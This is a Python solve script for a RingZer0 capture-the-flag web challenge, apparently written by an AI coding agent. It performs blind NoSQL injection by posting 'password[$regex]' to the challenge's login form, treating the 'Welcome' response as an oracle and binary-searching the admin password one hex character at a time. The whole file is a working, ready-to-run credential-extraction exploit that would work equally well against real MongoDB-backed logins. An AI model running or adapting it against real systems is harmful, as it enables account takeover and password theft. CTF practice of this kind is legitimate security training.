#!/usr/bin/env python3
import re
import time
from urllib.parse import urlencode
from urllib.request import Request, urlopen

BASE = "http://challenges.ringzer0ctf.com:10309/"
HEX = "0123456789abcdef"

def post(fields):
    data = urlencode(fields).encode()
    req = Request(
        BASE,
        data=data,
        headers={
            "User-Agent": "codex-ctf-solve/1.0",
            "Content-Type": "application/x-www-form-urlencoded",
        },
    )
    last = None
    for attempt in range(4):
        try:
            with urlopen(req, timeout=30) as resp:
                return resp.read().decode("utf-8", "replace")
        except Exception as exc:
            last = exc
            time.sleep(0.4 * (attempt + 1))
    raise last

def oracle(pattern):
    body = post({"username": "admin", "password[$regex]": pattern})
    return "Welcome. Keep looking" in body

def choose(prefix, alphabet):
    remaining = alphabet
    while len(remaining) > 1:
        mid = (len(remaining) + 1) // 2
        group = remaining[:mid]
        if oracle("^" + re.escape(prefix) + "[" + re.escape(group) + "]"):
            remaining = group
        else:
            remaining = remaining[mid:]
    return remaining

def main():
    # The app intentionally does not print the flag after login. The flag is the
    # forgotten admin password, recovered from the live Mongo-style regex oracle.
    prefix = "FLAG-"
    if not oracle("^" + re.escape(prefix)):
        raise SystemExit("admin password does not start with FLAG-")
    suffix_len = None
    for n in range(1, 65):
        if oracle("^" + re.escape(prefix) + "[0-9a-f]{" + str(n) + "}$"):
            suffix_len = n
            break
    if suffix_len is None:
        raise SystemExit("could not determine hex suffix length")
    for _ in range(suffix_len):
        prefix += choose(prefix, HEX)
    if not oracle("^" + re.escape(prefix) + "$"):
        raise SystemExit("recovered password failed exact oracle check")
    print(prefix)

if __name__ == "__main__":
    main()
